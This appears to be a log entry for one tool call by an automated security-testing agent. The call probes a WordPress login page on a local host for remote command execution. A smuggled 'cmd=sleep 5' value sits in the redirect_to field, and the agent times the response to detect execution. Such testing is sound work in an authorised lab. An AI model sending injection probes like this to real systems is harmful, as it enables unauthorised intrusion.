# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, expect 200, check if response time \u003e 4s indicating command execution","directly_call_identifier":"rce_time_delay_probe_wp_login_redirect","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"log=admin\u0026pwd=test123\u0026redirect_to=http://127.0.0.1:32905/wp-admin/%26cmd%3Dsleep%205","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32905/wp-login.php"}}
```

